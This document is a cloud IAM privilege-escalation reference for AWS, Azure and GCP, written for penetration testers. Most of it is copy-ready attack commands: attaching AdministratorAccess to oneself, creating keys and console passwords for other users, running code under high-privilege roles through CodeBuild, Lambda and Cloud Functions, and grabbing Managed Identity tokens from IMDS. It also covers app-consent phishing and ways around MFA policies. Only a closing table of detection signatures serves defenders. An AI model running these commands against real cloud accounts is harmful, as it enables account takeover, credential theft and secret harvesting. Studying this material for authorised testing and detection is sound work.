# Cloud IAM Privilege Escalation Reference

Detailed escalation paths per provider with exact CLI commands and detection signatures.

---

## AWS — Rhino Security Labs escalation paths (21 core + variants)

**AWS IAM privilege escalation — path matrix (Rhino Security Labs published 21 core paths; additional variants below):**

| Permission | Escalation method |
|---|---|
| `iam:CreatePolicyVersion` | Create new policy version with AdministratorAccess |
| `iam:SetDefaultPolicyVersion` | Restore an older, more permissive version |
| `iam:AttachUserPolicy` / `iam:AttachRolePolicy` / `iam:AttachGroupPolicy` | Attach AdminPolicy to self/role/group |
| `iam:PutUserPolicy` / `iam:PutRolePolicy` / `iam:PutGroupPolicy` | Inject inline admin policy |
| `iam:AddUserToGroup` | Join an admin group |
| `iam:UpdateAssumeRolePolicy` + `sts:AssumeRole` | Allow yourself to assume any role |
| `iam:CreateAccessKey` on another user | Create keys for a high-privilege user |
| `iam:CreateLoginProfile` / `iam:UpdateLoginProfile` | Console access for any user |
| `iam:PassRole` + `ec2:RunInstances` | Launch EC2 with high-privilege instance profile → query IMDS |
| `iam:PassRole` + `lambda:CreateFunction` + `lambda:InvokeFunction` | Lambda function with high-priv role |
| `iam:PassRole` + `lambda:CreateFunction` + `lambda:CreateEventSourceMapping` | Lambda triggered via DynamoDB stream |
| `lambda:UpdateFunctionCode` | Overwrite existing Lambda with high-priv role |
| `iam:PassRole` + `glue:CreateDevEndpoint` | Glue endpoint SSH → credentials via IMDS |
| `glue:UpdateDevEndpoint` | Inject SSH key into existing endpoint |
| `iam:PassRole` + `cloudformation:CreateStack` | CloudFormation stack runs code with passed role |
| `cloudformation:UpdateStack` | Update existing stack to execute arbitrary code |
| `iam:PassRole` + `datapipeline:CreatePipeline` + `datapipeline:PutPipelineDefinition` | Data Pipeline with high-priv role |
| `iam:PassRole` + `codebuild:CreateProject` | CodeBuild project executes arbitrary commands with role |
| `iam:PassRole` + `sagemaker:CreateNotebookInstance` | SageMaker notebook queries IMDS |
| `sagemaker:CreatePresignedNotebookInstanceUrl` | Get signed URL for existing notebook |
| `ssm:SendCommand` on EC2 | Run commands on instance (no SSH needed) |
| `ssm:StartSession` on EC2 | Interactive shell via SSM |
| `ec2instanceconnect:SendSSHPublicKey` | Push ephemeral SSH key to EC2 |
| `sts:AssumeRole` | Direct role assumption if trust allows |

**Key tool:** `pacu` (offensive AWS framework), `enumerate-iam`, PMapper, Cloudsplaining for automated path finding.

**OIDC / Workload Identity Federation abuse (modern vector):**
- If OIDC providers are configured (GitHub Actions, GitLab CI, Kubernetes), check for overly broad `Condition` on trust policies.
- A permissive `sub` wildcard (`token.actions.githubusercontent.com:sub: repo:org/*`) allows any repo in the org to assume the role.
- Enumerate OIDC providers: `aws iam list-open-id-connect-providers`
- Check trust policy condition: `aws iam get-role --role-name <role> --query 'Role.AssumeRolePolicyDocument'`

**EKS IRSA (IAM Roles for Service Accounts) misconfig:**
- Node IAM role often has `sts:AssumeRoleWithWebIdentity` and `eks.amazonaws.com/role-arn` annotations on pod service accounts — a pod with cluster-wide `secrets` or `pods/exec` can steal any IRSA-mapped role token.
- Trust policy conditions that omit `aud` (`sts.amazonaws.com`) or use only `StringLike` on the `sub` (e.g. `system:serviceaccount:*:*`) allow any pod to assume the role.
- Enumerate: `aws iam list-roles --query 'Roles[?AssumeRolePolicyDocument.Statement[?contains(Principal.Federated,\`oidc.eks\`)]]'` then inspect each condition block.

**KMS grant escalation:**
- `kms:CreateGrant` on a CMK lets you grant `Decrypt`/`Encrypt`/`GenerateDataKey` to any principal, including yourself — useful when key policies deny direct use but grants are unrestricted.
- `kms:PutKeyPolicy` on a CMK is a full-key takeover (replace policy with `Principal: *`).

### Category: Policies on current identity

| Path | Required permission | Command |
|------|--------------------|---------| 
| Create policy version | `iam:CreatePolicyVersion` | `aws iam create-policy-version --policy-arn <arn> --policy-document file://admin.json --set-as-default` |
| Restore old policy version | `iam:SetDefaultPolicyVersion` | `aws iam set-default-policy-version --policy-arn <arn> --version-id v2` |
| Attach policy to self | `iam:AttachUserPolicy` | `aws iam attach-user-policy --user-name $USER --policy-arn arn:aws:iam::aws:policy/AdministratorAccess` |
| Attach policy to group | `iam:AttachGroupPolicy` | `aws iam attach-group-policy --group-name <group> --policy-arn arn:aws:iam::aws:policy/AdministratorAccess` |
| Attach policy to assumable role | `iam:AttachRolePolicy` | `aws iam attach-role-policy --role-name <role> --policy-arn arn:aws:iam::aws:policy/AdministratorAccess` |
| Inline policy on self | `iam:PutUserPolicy` | `aws iam put-user-policy --user-name $USER --policy-name pwn --policy-document file://admin.json` |
| Inline policy on group | `iam:PutGroupPolicy` | `aws iam put-group-policy --group-name <group> --policy-name pwn --policy-document file://admin.json` |
| Inline policy on role | `iam:PutRolePolicy` | `aws iam put-role-policy --role-name <role> --policy-name pwn --policy-document file://admin.json` |
| Add self to admin group | `iam:AddUserToGroup` | `aws iam add-user-to-group --group-name <admin-group> --user-name $USER` |

### Category: Permissions on other users

| Path | Required permission | Command |
|------|--------------------|---------| 
| Create access key for other user | `iam:CreateAccessKey` | `aws iam create-access-key --user-name <target>` |
| Create console password for user | `iam:CreateLoginProfile` | `aws iam create-login-profile --user-name <target> --password '...' --no-password-reset-required` |
| Update console password for user | `iam:UpdateLoginProfile` | `aws iam update-login-profile --user-name <target> --password '...'` |

### Category: PassRole to services

| Path | Required permissions | Notes |
|------|---------------------|-------|
| EC2 with instance profile | `iam:PassRole` + `ec2:RunInstances` | SSH or user-data to reach IMDS |
| Lambda invoke | `iam:PassRole` + `lambda:CreateFunction` + `lambda:InvokeFunction` | Function runs code with passed role |
| Lambda via DynamoDB trigger | `iam:PassRole` + `lambda:CreateFunction` + `lambda:CreateEventSourceMapping` | No InvokeFunction needed |
| Lambda code update | `lambda:UpdateFunctionCode` | Overwrite existing function code |
| Glue endpoint create | `iam:PassRole` + `glue:CreateDevEndpoint` | SSH to endpoint, query IMDS |
| Glue endpoint update | `glue:UpdateDevEndpoint` | Inject SSH public key into existing endpoint |
| CloudFormation stack create | `iam:PassRole` + `cloudformation:CreateStack` | Stack runs template with passed role |
| CloudFormation stack update | `cloudformation:UpdateStack` | Update existing stack |
| Data Pipeline | `iam:PassRole` + `datapipeline:CreatePipeline` + `datapipeline:PutPipelineDefinition` | Pipeline executes AWS CLI commands |
| CodeBuild project | `iam:PassRole` + `codebuild:CreateProject` | BuildSpec runs arbitrary commands |
| SageMaker notebook | `iam:PassRole` + `sagemaker:CreateNotebookInstance` | Notebook queries IMDS for SA creds |
| SageMaker presigned URL | `sagemaker:CreatePresignedNotebookInstanceUrl` | Access existing notebook without SSH |

### Category: Assume role / trust manipulation

| Path | Required permissions |
|------|---------------------|
| Direct role assumption | `sts:AssumeRole` |
| Modify trust policy | `iam:UpdateAssumeRolePolicy` + `sts:AssumeRole` |

### Category: SSM / EC2 Connect (no SSH)

| Path | Required permissions |
|------|---------------------|
| SSM SendCommand | `ssm:SendCommand` on EC2 |
| SSM StartSession | `ssm:StartSession` on EC2 |
| EC2 Instance Connect | `ec2instanceconnect:SendSSHPublicKey` |

### CodeBuild / SageMaker / Glue escalation targets

```bash
# CodeBuild: create project with high-priv role (if iam:PassRole + codebuild:CreateProject)
aws codebuild create-project \
  --name my-project \
  --source type=NO_SOURCE,buildspec="version: 0.2\nphases:\n  build:\n    commands:\n      - aws sts get-caller-identity" \
  --artifacts type=NO_ARTIFACTS \
  --service-role <high-priv-role-arn> \
  --environment type=LINUX_CONTAINER,computeType=BUILD_GENERAL1_SMALL,image=aws/codebuild/standard:7.0
aws codebuild start-build --project-name my-project

# SageMaker: get presigned URL for existing notebook (if sagemaker:CreatePresignedNotebookInstanceUrl)
aws sagemaker create-presigned-notebook-instance-url \
  --notebook-instance-name <name>

# Glue: update dev endpoint SSH key (if glue:UpdateDevEndpoint)
aws glue update-dev-endpoint \
  --endpoint-name <name> \
  --public-key file://~/.ssh/id_rsa.pub
```

---

## Azure — Key escalation paths

**Azure privilege escalation paths:**
- `Microsoft.Authorization/roleAssignments/write` → grant yourself Subscription Owner.
- Managed Identity on VM with Contributor/Owner → query IMDS for OAuth token → full subscription control.
  ```bash
  # From inside a VM with Managed Identity
  az login --identity
  az role assignment list --assignee $(az account list --query '[0].id' -o tsv) --all
  # Or via IMDS directly
  curl -H "Metadata: true" \
    "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
  ```
- `Microsoft.Compute/virtualMachines/runCommand/action` → execute commands on any VM with contributor rights.
- Automation Account Runbook with high-privilege RunAs account → contributor can create and run runbooks to escalate.
- Service Principal with `Application.ReadWrite.All` → add credentials to any app registration → impersonate app with its permissions.
- Service Principal with `AppRoleAssignment.ReadWrite.All` + `RoleManagement.ReadWrite.Directory` → grant Global Admin to a controlled SP.
- App Consent Phishing: create multi-tenant app requesting `Mail.Read`, `Files.ReadWrite.All`, `User.ReadWrite.All`, target admin for consent → persistent access without credentials.
- Conditional Access bypass: enumerate CA policies via `az rest --method GET --uri 'https://graph.microsoft.com/v1.0/identity/conditionalAccess/policies'` — look for excluded users/groups, missing device-compliance clauses, or app exclusions (e.g. Azure CLI/PowerShell often exempted). Legacy auth (SMTP/IMAP/POP) and device code flow frequently sidestep MFA when CA does not target `Other clients`.
- Cross-tenant / multi-tenant app abuse (Storm-0558 pattern): a compromised or replay-forged signing key on a multi-tenant app can mint tokens accepted across foreign tenants. Enumerate multi-tenant apps: `az ad app list --query "[?signInAudience!='AzureADMyOrg'].{id:appId, name:displayName, audience:signInAudience}"`.

**Enumerate Entra ID (Azure AD) roles:**
```bash
az rest --method GET \
  --uri 'https://graph.microsoft.com/v1.0/roleManagement/directory/roleAssignments?$expand=principal,roleDefinition'
```

**Key tools:** `MicroBurst` (Azure subdomain enum + storage enum), `AzureHound` (BloodHound for Azure), `GraphRunner` (Graph API abuse).

### Managed Identity abuse

Highest-impact pattern: VM with Managed Identity assigned Owner/Contributor role.

```powershell
# From inside VM — authenticate as Managed Identity
az login --identity

# Get token via IMDS (PowerShell) — IMDS is HTTP only, non-routable
$token = (Invoke-WebRequest -Uri 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/' -Headers @{Metadata="true"} -UseBasicParsing -NoProxy).Content | ConvertFrom-Json

# Add user to Owner role using REST API with Managed Identity token
# (See NetSPI PoC: https://gist.github.com/kfosaaen/535a607e39fc9a63ec6798d99da132e8)
```

Impact scenarios:
- Identity has Subscription Owner → add any user as Owner.
- Identity has Contributor → lateral movement to other VMs via `az vm run-command invoke`.
- Identity has access to Key Vaults → dump all secrets including local/domain credentials.
- Identity has rights to other subscriptions → pivot to higher-value environments.

### Service Principal abuse

| Permission | Escalation |
|-----------|------------|
| `Application.ReadWrite.All` | Add client secret or cert to any app registration → impersonate with its API permissions |
| `AppRoleAssignment.ReadWrite.All` | Grant MS Graph `RoleManagement.ReadWrite.Directory` to controlled SP |
| `RoleManagement.ReadWrite.Directory` | Assign Global Administrator to any user or SP |

```bash
# Enumerate Service Principal permissions via Graph API
az rest --method GET \
  --uri 'https://graph.microsoft.com/v1.0/servicePrincipals?$select=displayName,appRoles,appId'
```

### Automation Account runbooks

If a user has `Microsoft.Automation/automationAccounts/runbooks/write` + `Microsoft.Automation/automationAccounts/jobs/write` but not direct VM access:
- Create a runbook that calls `az` or ARM REST API with the Automation Account's RunAs credentials.
- RunAs principal often has Contributor or higher at subscription level.

---

## GCP — Key escalation paths

**GCP privilege escalation paths:**
- `iam.serviceAccounts.actAs` → impersonate any service account via `--impersonate-service-account`.
- `iam.serviceAccountKeys.create` → create a persistent key for a high-privilege SA.
- `iam.roles.update` → add permissions to a custom role you own.
- `compute.instances.setServiceAccount` → replace instance SA with a higher-privilege one.
- `cloudfunctions.functions.create` + `iam.serviceAccounts.actAs` → Cloud Function with high-priv SA.
- `iam.serviceAccounts.implicitDelegation` → chain service account impersonation.
- Workload Identity Federation: check if external OIDC providers (GitHub, GitLab) are trusted with overly broad attribute mappings.
  ```bash
  # List workload identity pools
  gcloud iam workload-identity-pools list --location=global
  gcloud iam workload-identity-pools providers list --workload-identity-pool=<pool> --location=global
  ```

**GCP Organization Policy weaknesses:**
- `orgpolicy.policy.set` at folder/project level bypasses org-wide `iam.disableServiceAccountKeyCreation`, `iam.allowedPolicyMemberDomains`, and `compute.vmExternalIpAccess` constraints — check per-project overrides: `gcloud org-policies list --project=<id>` and `gcloud org-policies describe <constraint> --project=<id>`.
- Constraints inherited from ancestors can be relaxed by setting the policy on the project itself (boolean rules: a policy on the resource supersedes the parent's); a legacy `restore_default` policy re-enables key export.

**Key tools:** `gcp_scanner` (Google), `GCPBucketBrute` (Rhino), `ScoutSuite` for GCP.

### Service Account impersonation chain

```bash
# Impersonate a higher-privilege SA (requires iam.serviceAccounts.actAs)
gcloud --impersonate-service-account=<high-priv-sa>@<project>.iam.gserviceaccount.com \
  iam service-accounts list

# Create SA key for persistent access (requires iam.serviceAccountKeys.create)
gcloud iam service-accounts keys create /tmp/key.json \
  --iam-account=<sa>@<project>.iam.gserviceaccount.com
```

### Workload Identity Federation — overly broad conditions

```bash
# Find pools and providers
gcloud iam workload-identity-pools list --location=global
gcloud iam workload-identity-pools providers describe <provider> \
  --workload-identity-pool=<pool> --location=global

# Inspect attribute conditions — look for wildcards like:
# attribute.repository=="org/*"  or missing conditions entirely
```

### Cloud Function escalation

```bash
# Create function with high-priv SA (requires iam.serviceAccounts.actAs on the SA + cloudfunctions.functions.create)
gcloud functions deploy pwn-func \
  --runtime python312 \
  --trigger-http \
  --service-account <high-priv-sa>@<project>.iam.gserviceaccount.com \
  --source <path>

# Invoke to execute code as high-priv SA
gcloud functions call pwn-func
```

---

## Detection signatures

| Cloud | API call / event | Attack it reveals |
|-------|-----------------|-------------------|
| AWS | `iam:CreatePolicyVersion` | Policy-version escalation |
| AWS | `iam:AttachUserPolicy` / `iam:PutUserPolicy` | Direct policy attachment |
| AWS | `iam:CreateAccessKey` on another user | Key creation for lateral move |
| AWS | `iam:UpdateLoginProfile` on another user | Console password hijack |
| AWS | `s3:GetObject` high volume or `s3:ListBucket` on multiple buckets | Storage enumeration |
| AWS | `ec2:RunInstances` with `IamInstanceProfile` (non-standard role) | PassRole → EC2 escalation |
| AWS | `lambda:UpdateFunctionCode` | Lambda code injection |
| AWS | `ssm:SendCommand` / `ssm:StartSession` | No-SSH lateral movement |
| AWS | `sts:AssumeRole` from unexpected principal | Cross-account pivot |
| AWS | `secretsmanager:GetSecretValue` / `ssm:GetParameters` (new principal) | Secrets harvest |
| AWS | EC2 IMDS credentials used outside the instance (GuardDuty: UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration) | Credential exfiltration |
| Azure | `Microsoft.Authorization/roleAssignments/write` | RBAC escalation |
| Azure | `Microsoft.KeyVault/vaults/secrets/read` | Key Vault enumeration |
| Azure | `Microsoft.Compute/virtualMachines/runCommand/action` | VM command execution |
| Azure | Managed Identity sign-in from unexpected IP | Managed Identity abuse |
| Azure | App role assignment for high-privilege Graph permission | Service Principal escalation |
| GCP | `iam.serviceAccountKeys.create` | SA key theft |
| GCP | `compute.instances.setServiceAccount` | Privilege escalation |
| GCP | `cloudfunctions.functions.create` with high-priv SA | Serverless escalation |
